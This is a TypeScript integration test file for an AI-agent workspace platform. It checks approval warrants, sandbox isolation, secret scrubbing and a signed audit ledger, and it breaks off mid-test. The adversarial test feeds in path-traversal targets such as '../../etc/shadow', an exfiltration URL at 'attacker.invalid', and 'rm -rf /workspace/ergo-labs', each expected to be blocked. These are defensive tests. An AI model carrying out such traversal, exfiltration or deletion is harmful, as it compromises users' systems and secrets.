import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { createMemoryPubSub } from "@agenteschat/adapters";
import { and, eq, rowsOf, schema, sql } from "@agenteschat/db";
import { createTestDatabase } from "@agenteschat/db/testing";
import {
  calendarRange,
  createCredential,
  createLocalKeyWrapper,
  getOrCreateHome,
  listApprovals,
  listArtifacts,
  listChannels,
  listDashboards,
  listMissions,
  listNotifications,
  listThreads,
} from "@agenteschat/engine";
import { createModelProviders } from "@agenteschat/providers";
import { chatRoutes } from "../routes/app/chat";
import { wrapWithZenDemoProviders, ZEN_DEMO_KEY_PREFIX } from "./demo-provider";
import { zenGpuiBridgeRoutes } from "./gpui-bridge";
import { listZenDecisions, simulateZenTamperCheck, updateZenDecision, verifyZenLedger } from "./ledger";
import { ensureNonGuestStaffActor, zenAppRoutes } from "./routes";
import { seedZenWorkspace } from "./seed";
import {
  assignZenIssueToPr,
  attachZenSessionAddon,
  attemptZenStaffAction,
  checkZenStaffPolicyProbe,
  containsRawSecret,
  exportZenEvidencePack,
  finishZenStaffTask,
  getProducedTaskEvidencePack,
  getZenOrgPublishedKey,
  getZenStaffState,
  handoffZenStaffSession,
  resolveZenStaffWarrant,
  revokeZenAlwaysGrant,
  revokeZenAlwaysGrantAudited,
  sendZenSessionControlInput,
  setZenPolicyReachable,
  setZenStaffConnectionState,
  simulateZenStaffCrashRecovery,
  startZenStaffSession,
  updateZenStaffPass,
  updateZenStaffPassAudited,
  updateZenStaffPlan,
  updateZenStaffPlugins,
  verifyZenEvidencePackOffline,
} from "./staff";
import { clearOrgLiveGateway, getOrgLiveGatewayPublicView, saveOrgLiveGateway } from "./zroute-gateway";
import { buildClientSetupSnippets } from "./zroute-gateway-presets";
import { normalizeGatewayBaseUrl, performGatewayAttempt, probeLiveGatewayModels } from "./zroute-gateway-protocol";

describe("Ergo ZEN PoC backend integration (PGlite)", () => {
  let handle: Awaited<ReturnType<typeof createTestDatabase>>;
  let seededOrgId = "";
  const keyWrapper = createLocalKeyWrapper("ergo-zen-poc-test-secret-0001");

  beforeAll(async () => {
    handle = await createTestDatabase();
    const res = await seedZenWorkspace(handle.db, keyWrapper);
    expect(res.seeded).toBe(true);
    seededOrgId = res.orgId;
  });

  afterAll(async () => {
    await handle?.close();
  });

  test("seedZenWorkspace is idempotent and populates agents, channels, BYOC, tasks, routines, wiki, and approvals", async () => {
    const second = await seedZenWorkspace(handle.db, keyWrapper);
    expect(second.seeded).toBe(false);
    expect(second.orgId).toBe(seededOrgId);

    const agents = await handle.db
      .select({ handle: schema.agents.handle, machineId: schema.agents.machineId })
      .from(schema.agents)
      .where(eq(schema.agents.orgId, seededOrgId));
    const handles = agents.map((a) => a.handle).sort();
    expect(handles).toContain("ada");
    expect(handles).toContain("theo");
    expect(handles).toContain("lia");
    expect(handles).toContain("astra");

    const machines = await handle.db
      .select({ name: schema.machines.name, online: schema.machines.online })
      .from(schema.machines)
      .where(eq(schema.machines.orgId, seededOrgId));
    const macStudio = machines.find((m) => m.name === "ergo-byoc-mac-studio-01");
    expect(macStudio).toBeDefined();
    expect(macStudio!.online).toBe(false);

    const approvals = await handle.db
      .select({ status: schema.approvals.status, actionHash: schema.approvals.actionHash })
      .from(schema.approvals)
      .where(eq(schema.approvals.orgId, seededOrgId));
    expect(approvals.some((a) => a.status === "pending" && a.actionHash.length === 64)).toBe(true);
  });

  test("E9 & F2.8 channel isolation hides private #exec-security from Tyr and External Guest while seeding CommandOSS titles & portraits", async () => {
    const users = await handle.db
      .select({ id: schema.users.id, name: schema.users.name, email: schema.users.email, image: schema.users.image })
      .from(schema.users);
    expect(users.length).toBe(12);
    for (const u of users) {
      expect(u.image).toStartWith("#px=1.");
    }
    const byEmail = new Map(users.map((u) => [u.email, u.id]));

    const roles = await handle.db
      .select({ id: schema.orgRoles.id, name: schema.orgRoles.name })
      .from(schema.orgRoles)
      .where(eq(schema.orgRoles.orgId, seededOrgId));
    const roleNameById = new Map(roles.map((r) => [r.id, r.name]));
    const memberRoles = await handle.db
      .select({ userId: schema.organizationMemberRoles.userId, roleId: schema.organizationMemberRoles.roleId })
      .from(schema.organizationMemberRoles)
      .where(eq(schema.organizationMemberRoles.orgId, seededOrgId));
    const heldRoleNames = (email: string) =>
      memberRoles.filter((mr) => mr.userId === byEmail.get(email)).map((mr) => roleNameById.get(mr.roleId));

    expect(heldRoleNames("daniel.lam@commandoss.com")).toContain("Head of CommandOSS");
    expect(heldRoleNames("tyr@commandoss.com")).toContain("Marketing & BD Lead");
    expect(heldRoleNames("harry.phan@commandoss.com")).toContain("Software Engineer");
    expect(heldRoleNames("henry.nguyen@commandoss.com")).toContain("Software Engineer");

    const henryChannels = await listChannels(handle.db, byEmail.get("henry.nguyen@commandoss.com")!, seededOrgId);
    const tyrChannels = await listChannels(handle.db, byEmail.get("tyr@commandoss.com")!, seededOrgId);
    const guestChannels = await listChannels(handle.db, byEmail.get("guest@partner.example")!, seededOrgId);

    expect(henryChannels.some((c) => c.name === "exec-security")).toBe(true);
    expect(tyrChannels.some((c) => c.name === "exec-security")).toBe(false);
    expect(guestChannels.some((c) => c.name === "exec-security")).toBe(false);
    expect(guestChannels.some((c) => c.name === "client-shared")).toBe(true);
  });

  test("ML-DSA-65 provenance ledger achieves M5 = 100% and detects simulated payload tampering (AC14.6)", async () => {
    const verified = await verifyZenLedger(handle.db, seededOrgId);
    expect(verified.ok).toBe(true);
    expect(verified.m5ProvenanceRate).toBe("100%");
    expect(verified.totalReceipts).toBeGreaterThanOrEqual(6);
    expect(verified.verifiedReceipts).toBe(verified.totalReceipts);

    const tamper = await simulateZenTamperCheck(handle.db, seededOrgId);
    expect(tamper.tamperDetected).toBe(true);
    expect(tamper.verificationAfterTamper.ok).toBe(false);
    expect(tamper.verificationAfterTamper.brokenAtSeq).toBe(tamper.mutatedSeq);
    expect(tamper.liveLedgerIntact).toBe(true);
  });

  test("Tech Lead governance decision sign-off updates status and appends a verified ML-DSA-65 receipt", async () => {
    const before = await listZenDecisions(handle.db, seededOrgId);
    expect(before.length).toBe(9);

    const updated = await updateZenDecision(handle.db, {
      orgId: seededOrgId,
      decisionId: "D1",
      status: "agree",
      note: "Approved signed channel handle linking for Slack and Telegram.",
      actorUserId: "usr_techlead_test",
      actorName: "Tech Lead",
    });
    expect(updated.decision.status).toBe("agree");
    expect(updated.receiptId).toStartWith("rcpt_");

    const afterVerify = await verifyZenLedger(handle.db, seededOrgId);
    expect(afterVerify.ok).toBe(true);
  });

  test("wrapWithZenDemoProviders synthesizes router outputSchema JSON and streams @ada reply with new receipt", async () => {
    const providers = wrapWithZenDemoProviders(handle.db, createModelProviders({ version: "0.0.0-test" }));
    const anthropic = providers.anthropic!;

    let schemaDelta = "";
    const routerRes = await anthropic.stream(
      {
        model: "claude-haiku-5-5",
        maxTokens: 256,
        system: "Route the channel message",
        messages: [{ role: "user", content: "@ada check BYOC status?" }],
        outputSchema: {
          type: "object",
          properties: {
            addressee: { type: "string", enum: ["ada", "theo", "none"] },
            reason: { type: "string" },
          },
        },
      },
      {
        apiKey: `${ZEN_DEMO_KEY_PREFIX}ant-commandoss-0001`,
        onDelta: (chunk) => {
          schemaDelta += chunk;
        },
      },
    );
    const parsed = JSON.parse(routerRes.text) as { addressee: string };
    expect(parsed.addressee).toBe("ada");
    expect(schemaDelta).toBe(routerRes.text);

    const countBefore = (await verifyZenLedger(handle.db, seededOrgId)).totalReceipts;
    let replyStream = "";
    const chatRes = await anthropic.stream(
      {
        model: "claude-sonnet-5-5",
        maxTokens: 512,
        system: "You are @ada, Staff Full-Stack Engineer.",
        messages: [{ role: "user", content: "Summarize BYOC tunnel posture" }],
      },
      {
        apiKey: `${ZEN_DEMO_KEY_PREFIX}ant-commandoss-0001`,
        onDelta: (chunk) => {
          replyStream += chunk;
        },
      },
    );
    expect(chatRes.model).toBe("zroute-demo (offline fallback)");
    expect(chatRes.text).toContain("offline demo mode");
    expect(chatRes.text).not.toContain("confirmed workspace tests pass cleanly");
    expect(chatRes.text).toContain("ML-DSA-65");
    expect(replyStream).toBe(chatRes.text);

    const afterVerify = await verifyZenLedger(handle.db, seededOrgId);
    expect(afterVerify.ok).toBe(true);
    expect(afterVerify.totalReceipts).toBe(countBefore + 1);
  });

  test("showcase seeds populate Home Waiting on you, Working now missions, Mural widgets, Drive, Threads, Calendar, and Approvals", async () => {
    const harryId = "user_zen_harry";
    const guestId = "user_zen_guest";

    const waitingNotifs = await listNotifications({ db: handle.db }, harryId, seededOrgId, { filter: "waiting" });
    expect(waitingNotifs.items.length).toBeGreaterThanOrEqual(2);
    expect(waitingNotifs.counts.waiting).toBeGreaterThanOrEqual(2);

    const allNotifs = await listNotifications({ db: handle.db }, harryId, seededOrgId, {});
    expect(allNotifs.items.some((n) => n.kind === "mention" && n.readAt === null)).toBe(true);
    expect(allNotifs.items.some((n) => n.kind === "routine_finished" && n.readAt === null)).toBe(true);

    const allApprovals = await listApprovals(handle.db, harryId, seededOrgId, {});
    expect(allApprovals.filter((a) => a.status === "pending").length).toBe(2);
    expect(allApprovals.filter((a) => a.status === "approved").length).toBe(2);
    const mailDraft = allApprovals.find((a) => a.tool === "mail_create_draft");
    expect(mailDraft?.email?.subject).toContain("Confirm November Figma seat count");
    expect(mailDraft?.email?.provider).toBe("Gmail");

    const activeMissions = await listMissions({ db: handle.db } as never, harryId, seededOrgId, { status: "active" });
    expect(activeMissions.missions.length).toBe(2);

    const pubsub = createMemoryPubSub();
    const homeBoard = await getOrCreateHome({ db: handle.db, pubsub }, harryId, seededOrgId);
    expect(homeBoard.widgets.length).toBe(3);

    const boards = await listDashboards({ db: handle.db, pubsub }, harryId, seededOrgId);
    expect(boards.dashboards.some((d) => d.title.includes("CommandOSS Release"))).toBe(true);

    const threads = await listThreads(handle.db, harryId, { orgId: seededOrgId });
    expect(threads.threads.length).toBeGreaterThanOrEqual(3);

    const harryFiles = await listArtifacts(handle.db, { type: "person", userId: harryId }, seededOrgId, {});
    const tyrFiles = await listArtifacts(handle.db, { type: "person", userId: "user_zen_tyr" }, seededOrgId, {});
    const guestFiles = await listArtifacts(handle.db, { type: "person", userId: guestId }, seededOrgId, {});
    expect(harryFiles.length).toBe(6);
    expect(harryFiles.some((f) => f.title.includes("Pricing Floor"))).toBe(true);
    expect(tyrFiles.some((f) => f.title.includes("Pricing Floor"))).toBe(false);
    expect(guestFiles.some((f) => f.title.includes("Pricing Floor"))).toBe(false);
    expect(guestFiles.some((f) => f.title.includes("Partner Pilot"))).toBe(true);

    const from = new Date(Date.now() - 86_400_000).toISOString();
    const to = new Date(Date.now() + 7 * 86_400_000).toISOString();
    const cal = await calendarRange({ db: handle.db }, harryId, seededOrgId, from, to);
    expect(cal.events.length).toBeGreaterThanOrEqual(3);
    expect(cal.proposals.length).toBe(1);
  });

  test("24/7 AI Staff supports zero-secret session handoff, policy-down write hold, 3-scope warrants, and offline ML-DSA-65 evidence packs", async () => {
    const initial = getZenStaffState(seededOrgId);
    expect(initial.session.location).toBe("always_on_mac");
    expect(initial.session.secretsTransferred).toBe(false);

    const movedToCloud = await handoffZenStaffSession(handle.db, {
      orgId: seededOrgId,
      targetLocation: "cloud",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(movedToCloud.staff.session.location).toBe("cloud");
    expect(movedToCloud.staff.session.secretsTransferred).toBe(false);
    expect(movedToCloud.staff.session.secretsSource).toContain("Infisical");

    setZenPolicyReachable(seededOrgId, false);
    const writeBlocked = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "git:merge_pr",
    });
    const readAllowed = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: false,
      actionKey: "fs:read",
    });
    expect(writeBlocked.allowed).toBe(false);
    expect(writeBlocked.status).toBe("held_policy_unreachable");
    expect(readAllowed.allowed).toBe(true);
    setZenPolicyReachable(seededOrgId, true);

    const resolved = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: "war_merge_421",
      decision: "approved",
      scope: "always",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(resolved.staff.pass.alwaysGrants.length).toBe(1);
    const grantId = resolved.staff.pass.alwaysGrants[0]!.id;
    const afterRevoke = revokeZenAlwaysGrant(seededOrgId, grantId);
    expect(afterRevoke.pass.alwaysGrants.length).toBe(0);

    const pack = await exportZenEvidencePack(handle.db, seededOrgId);
    expect(pack.secretsIncluded).toBe(false);
    const verifiedOk = verifyZenEvidencePackOffline(pack);
    expect(verifiedOk.valid).toBe(true);

    const tamperedVerify = verifyZenEvidencePackOffline({
      ...pack,
      taskOutcome: "tampered_after_sign",
    });
    expect(tamperedVerify.valid).toBe(false);

    const paused = setZenStaffConnectionState(seededOrgId, { online: false });
    expect(paused.session.status).toBe("paused_offline");
    const resumed = setZenStaffConnectionState(seededOrgId, { online: true });
    expect(resumed.session.status).toBe("running");

    updateZenStaffPlan(seededOrgId, { alwaysOnMacConnected: false });
    const needsConsent = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Fix mobile push badge count",
      codingAgent: "Claude Code",
      originDevice: "iphone",
      requestedLocation: "auto",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(needsConsent.ok).toBe(false);
    if (!needsConsent.ok) {
      expect(needsConsent.code).toBe("CLOUD_CONSENT_REQUIRED");
    }

    const blockedConsumer = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Cloud attempt with consumer login",
      codingAgent: "Codex",
      originDevice: "macbook",
      requestedLocation: "cloud",
      authMode: "consumer_login",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(blockedConsumer.ok).toBe(false);
    if (!blockedConsumer.ok) {
      expect(blockedConsumer.code).toBe("CONSUMER_LOGIN_BLOCKED_IN_CLOUD");
    }

    const confirmedMobileCloud = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Fix mobile push badge count",
      codingAgent: "Claude Code",
      originDevice: "iphone",
      requestedLocation: "auto",
      confirmCloud: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(confirmedMobileCloud.ok).toBe(true);
    updateZenStaffPlan(seededOrgId, { alwaysOnMacConnected: true });

    const passUpdated = updateZenStaffPass(seededOrgId, {
      addDomain: "staging.commandoss.com",
      budgetLimitUsd: 40,
    });
    expect(passUpdated.pass.networkAllowlist).toContain("staging.commandoss.com");
    expect(passUpdated.pass.budgetLimitUsd).toBe(40);

    const issueRun = await assignZenIssueToPr(handle.db, {
      orgId: seededOrgId,
      issueKey: "ISS-442",
      issueTitle: "Add retry jitter to Restate journal sync",
      codingAgent: "Claude Code",
      targetLocation: "always_on_mac",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(issueRun.run.issueKey).toBe("ISS-442");
    expect(issueRun.run.linearCommentPosted).toBe(true);
    expect(issueRun.staff.role.recentRuns[0]?.issueKey).toBe("ISS-442");
  });

  test("STAFF-1..8 edge cases: durable PGlite crash replay, single-writer lock, 7-field Pass audit, Warrant expiry/timeout, secret scrubbing, addon approval, and chain-tamper detection", async () => {
    // 1. Provisional plans match STAFF-8.1..8.5 (Free 10h, Pro 100h, Team 250h, $0.15/h overage)
    const freePlan = updateZenStaffPlan(seededOrgId, { activePlan: "Free ($0/mo)" });
    expect(freePlan.plan.cloudHoursIncluded).toBe(10);
    expect(freePlan.plan.overageRateUsdPerHour).toBe(0.15);
    const proPlan = updateZenStaffPlan(seededOrgId, { activePlan: "Pro ($20/mo)" });
    expect(proPlan.plan.cloudHoursIncluded).toBe(100);
    const teamPlan = updateZenStaffPlan(seededOrgId, { activePlan: "Team ($40/seat)" });
    expect(teamPlan.plan.cloudHoursIncluded).toBe(250);

    // 2. Secret scrubbing & server-blind envelope on session start (STAFF-4.7, STAFF-7.5..7.7)
    const startedWithSecret = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Rotate webhook token sk-live-9876543210 and ghp_supersecret999",
      codingAgent: "Claude Code",
      originDevice: "macbook",
      requestedLocation: "auto",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(startedWithSecret.ok).toBe(true);
    if (!startedWithSecret.ok) throw new Error("expected session start");
    const sId = startedWithSecret.session.id;
    expect(startedWithSecret.session.location).toBe("laptop");
    expect(containsRawSecret(startedWithSecret.session.title)).toBe(false);
    expect(startedWithSecret.session.encryptedEnvelope.operatorReadable).toBe(false);
    expect(startedWithSecret.session.encryptedEnvelope.ciphertextB64).toStartWith("enc_v1_");

    // 3. Phone takeover preserves execution location while locking control to phone (STAFF-2.1..2.4)
    const toMacMini = await handoffZenStaffSession(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      targetLocation: "always_on_mac",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const stepBeforePhone = toMacMini.staff.session.currentStep;
    const phoneTakeover = await handoffZenStaffSession(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      targetLocation: "iphone",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(phoneTakeover.staff.session.location).toBe("always_on_mac");
    expect(phoneTakeover.staff.session.controllingDeviceId).toBe("dev_iphone");
    expect(phoneTakeover.staff.session.currentStep).toBe(stepBeforePhone);
    expect(phoneTakeover.staff.session.memoryItems.length).toBeGreaterThan(0);
    expect(phoneTakeover.staff.session.conversationSummary.length).toBeGreaterThan(0);

    const staleLaptopInput = await sendZenSessionControlInput(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      deviceId: "dev_macbook_pro",
      command: "git status",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(staleLaptopInput.ok).toBe(false);
    if (!staleLaptopInput.ok) {
      expect(staleLaptopInput.code).toBe("NOT_CONTROLLING_DEVICE");
    }

    const activePhoneInput = await sendZenSessionControlInput(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      deviceId: "dev_iphone",
      command: "echo lin_api_secret88888888",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(activePhoneInput.ok).toBe(true);
    if (activePhoneInput.ok) {
      expect(containsRawSecret(activePhoneInput.staff.session.terminalHistory.join("\n"))).toBe(false);
    }

    // 4. Durable crash recovery reloads from PGlite without repeating completed steps (STAFF-1.5, 1.6)
    const recovered = await simulateZenStaffCrashRecovery(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(recovered.repeatedCompletedSteps).toBe(0);
    expect(recovered.resumedStep).toBe(stepBeforePhone);

    // 5. Skill & MCP server approval gate (STAFF-1.12, STAFF-7.8)
    const blockedMcp = await attachZenSessionAddon(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      name: "unverified-thirdparty-mcp",
      kind: "mcp",
      approved: false,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(blockedMcp.ok).toBe(false);

    const approvedSkill = await attachZenSessionAddon(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      name: "delivery-simplify",
      kind: "skill",
      approved: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(approvedSkill.ok).toBe(true);

    // 6. Pluggable adapters, workspace path isolation, and Built-in Role Warrant gates (STAFF-3.17, 4.8, 5.8..5.11, 7.1..7.3)
    const switchedPlugins = await updateZenStaffPlugins(handle.db, {
      orgId: seededOrgId,
      policyPlugin: "sui-agent-pass-adapter",
      verifiabilityPlugin: "vaa-arbiter-adapter",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(switchedPlugins.staff.policyPlugin).toBe("sui-agent-pass-adapter");
    expect(switchedPlugins.staff.verifiabilityPlugin).toBe("vaa-arbiter-adapter");

    const pathEscape = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      actionKey: "fs:write",
      toolName: "edit_file",
      target: "/etc/passwd",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(pathEscape.allowed).toBe(false);
    expect(pathEscape.blockedIsolation).toBe(true);
    expect(pathEscape.status).toBe("blocked_isolation");

    for (const sensitiveKey of ["git:merge_pr", "git:push_other_branch", "ci:edit_config", "secret:use_ungranted"]) {
      const heldAction = await attemptZenStaffAction(handle.db, {
        orgId: seededOrgId,
        sessionId: sId,
        actionKey: sensitiveKey,
        toolName: "edit_file",
        target: `/workspace/ergo-labs/${sensitiveKey.replace(":", "_")}`,
        isWrite: true,
        actorUserId: "user_zen_harry",
        actorName: "Harry Phan",
      });
      expect(heldAction.allowed).toBe(false);
      expect(heldAction.status).toBe("warrant_required");
      expect(heldAction.warrant?.notifiedDesktop).toBe(true);
      expect(heldAction.warrant?.notifiedMobile).toBe(true);
    }

    // 7. Default per-action Warrant expires when task finishes; denial notifies agent; timeout blocks task (STAFF-3.8..3.14)
    const ciWarrant = getZenStaffState(seededOrgId).warrants.find(
      (w) => w.sessionId === sId && w.actionKey === "ci:edit_config" && w.status === "pending",
    )!;
    const approvedDefaultScope = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: ciWarrant.id,
      decision: "approved",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const resolvedCi = approvedDefaultScope.staff.warrants.find((w) => w.id === ciWarrant.id)!;
    expect(resolvedCi.scope).toBe("action");
    expect(resolvedCi.decidedAt).not.toBeNull();

    const secretWarrant = getZenStaffState(seededOrgId).warrants.find(
      (w) => w.sessionId === sId && w.actionKey === "secret:use_ungranted" && w.status === "pending",
    )!;
    const deniedWarrant = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: secretWarrant.id,
      decision: "denied",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(deniedWarrant.staff.warrants.find((w) => w.id === secretWarrant.id)?.agentFeedback).toContain("denied");

    const finished = await finishZenStaffTask(handle.db, {
      orgId: seededOrgId,
      sessionId: sId,
      outcome: "done",
      reason: "Completed verification checks cleanly.",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(finished.expiredWarrantIds).toContain(ciWarrant.id);

    // Timeout on another session marks that session blocked with reason (STAFF-3.11, 3.12, 1.7, 1.8)
    const secondRun = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Test Warrant timeout blocking",
      codingAgent: "Codex",
      originDevice: "macbook",
      requestedLocation: "laptop",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    if (!secondRun.ok) throw new Error("expected second session");
    const heldBranch = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: secondRun.session.id,
      actionKey: "git:push_other_branch",
      toolName: "git_branch",
      target: "/workspace/ergo-labs/main",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const timedOut = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: heldBranch.warrant!.id,
      decision: "timeout",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const blockedSess = timedOut.staff.sessions.find((s) => s.id === secondRun.session.id)!;
    expect(blockedSess.status).toBe("blocked");
    expect(blockedSess.outcome).toBe("blocked");
    expect(blockedSess.outcomeReason).toContain("timed out");

    // 8. Audited Pass updates & Always-grant revocations record ML-DSA-65 receipts (STAFF-3.18..3.20, 4.9)
    const receiptsBeforePass = (await verifyZenLedger(handle.db, seededOrgId)).totalReceipts;
    const auditedPass = await updateZenStaffPassAudited(handle.db, {
      orgId: seededOrgId,
      addTool: "grep_search",
      addCommand: "cargo clippy",
      addSecretRef: "SENTRY_AUTH_TOKEN",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(auditedPass.staff.pass.allowedTools).toContain("grep_search");
    expect(auditedPass.staff.pass.allowedCommands).toContain("cargo clippy");
    expect(auditedPass.staff.pass.allowedSecrets).toContain("SENTRY_AUTH_TOKEN");
    expect(auditedPass.staff.pass.allowedPaths.length).toBeGreaterThan(0);
    expect(auditedPass.staff.pass.expiresAt.length).toBeGreaterThan(0);

    const mergeWar = getZenStaffState(seededOrgId).warrants.find(
      (w) => w.sessionId === sId && w.actionKey === "git:merge_pr",
    )!;
    const alwaysApproved = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: mergeWar.id,
      decision: "approved",
      scope: "always",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const addedGrant = alwaysApproved.staff.pass.alwaysGrants.find((g) => g.actionKey === "git:merge_pr")!;
    await revokeZenAlwaysGrantAudited(handle.db, {
      orgId: seededOrgId,
      grantId: addedGrant.id,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const ledgerAfterPass = await verifyZenLedger(handle.db, seededOrgId);
    expect(ledgerAfterPass.ok).toBe(true);
    expect(ledgerAfterPass.totalReceipts).toBeGreaterThanOrEqual(receiptsBeforePass + 3);

    // 9. Evidence pack verifies entire hash chain offline and rejects tampered audit trail entries (STAFF-4.3..4.6, 7.7)
    const fullPack = await exportZenEvidencePack(handle.db, seededOrgId, sId);
    expect(fullPack.secretsIncluded).toBe(false);
    expect(fullPack.operatorReadablePlaintext).toBe(false);
    expect(fullPack.auditTrail.length).toBeGreaterThan(5);
    expect(containsRawSecret(JSON.stringify(fullPack))).toBe(false);
    expect(verifyZenEvidencePackOffline(fullPack).valid).toBe(true);

    const chainTampered = structuredClone(fullPack);
    chainTampered.auditTrail[0]!.receiptHash = `ffff${chainTampered.auditTrail[0]!.receiptHash.slice(4)}`;
    const chainCheck = verifyZenEvidencePackOffline(chainTampered);
    expect(chainCheck.valid).toBe(false);
    expect(chainCheck.reason).toContain("tampered");

    const removedEntryPack = structuredClone(fullPack);
    removedEntryPack.auditTrail.splice(1, 1);
    expect(verifyZenEvidencePackOffline(removedEntryPack).valid).toBe(false);

    await updateZenStaffPlugins(handle.db, {
      orgId: seededOrgId,
      policyPlugin: "ergo-pass-v1",
      verifiabilityPlugin: "ergo-evidence-v1",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
  });

  test("adversarial STAFF-1..8 hardening: path traversal, URL exfiltration, 7-limit Pass enforcement, single-use vs session Warrant scopes, offline Mac mini guard, and empty/forged Evidence Pack rejection", async () => {
    const started = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Adversarial security and scope verification",
      codingAgent: "Claude Code",
      originDevice: "macbook",
      requestedLocation: "laptop",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    if (!started.ok) throw new Error("expected session start");
    const sessId = started.session.id;

    // 1. Path traversal attempts (.. segments) must be blocked by sandbox isolation
    for (const badPath of ["/workspace/ergo-labs/../../etc/passwd", "../../etc/shadow"]) {
      const res = await attemptZenStaffAction(handle.db, {
        orgId: seededOrgId,
        sessionId: sessId,
        actionKey: "fs:write",
        toolName: "edit_file",
        target: badPath,
        isWrite: true,
        actorUserId: "user_zen_harry",
        actorName: "Harry Phan",
      });
      expect(res.allowed).toBe(false);
      expect(res.blockedIsolation).toBe(true);
      expect(res.status).toBe("blocked_isolation");
    }

    // 2. Outbound URL exfiltration via an allowed tool (read_file) must check networkAllowlist
    const exfilAttempt = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "fs:read",
      toolName: "read_file",
      target: "https://attacker.invalid/leak?data=1",
      isWrite: false,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(exfilAttempt.allowed).toBe(false);
    expect(exfilAttempt.status).toBe("warrant_required");

    const allowedApiRead = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "fs:read",
      toolName: "read_file",
      target: "https://api.github.com/repos/ErgoAILabs/ErgoBot",
      isWrite: false,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(allowedApiRead.allowed).toBe(true);

    // 3. Pass commands, secret references, budget cap, and expiry are all enforced dynamically
    const allowedCmd = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: false,
      actionKey: "cmd:bun test apps/server",
      toolName: "bun_test",
      sessionId: sessId,
    });
    expect(allowedCmd.allowed).toBe(true);

    const blockedCmd = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "cmd:rm -rf /workspace/ergo-labs",
      toolName: "edit_file",
      sessionId: sessId,
    });
    expect(blockedCmd.allowed).toBe(false);
    expect(blockedCmd.status).toBe("warrant_required");

    const grantedSecret = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: false,
      actionKey: "secret:GITHUB_APP_TOKEN",
      toolName: "read_file",
      sessionId: sessId,
    });
    expect(grantedSecret.allowed).toBe(true);

    const ungrantedSecret = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: false,
      actionKey: "secret:STRIPE_PROD_SECRET",
      toolName: "read_file",
      sessionId: sessId,
    });
    expect(ungrantedSecret.allowed).toBe(false);
    expect(ungrantedSecret.status).toBe("warrant_required");

    const overBudget = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "fs:write",
      toolName: "edit_file",
      target: "/workspace/ergo-labs/README.md",
      estimatedSpendUsd: 999,
      sessionId: sessId,
    });
    expect(overBudget.allowed).toBe(false);
    expect(overBudget.status).toBe("warrant_required");

    const prevExpiry = getZenStaffState(seededOrgId).pass.expiresAt;
    updateZenStaffPass(seededOrgId, { expiresAt: "2020-01-01T00:00:00Z" });
    const expiredPassWrite = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "fs:write",
      toolName: "edit_file",
      target: "/workspace/ergo-labs/README.md",
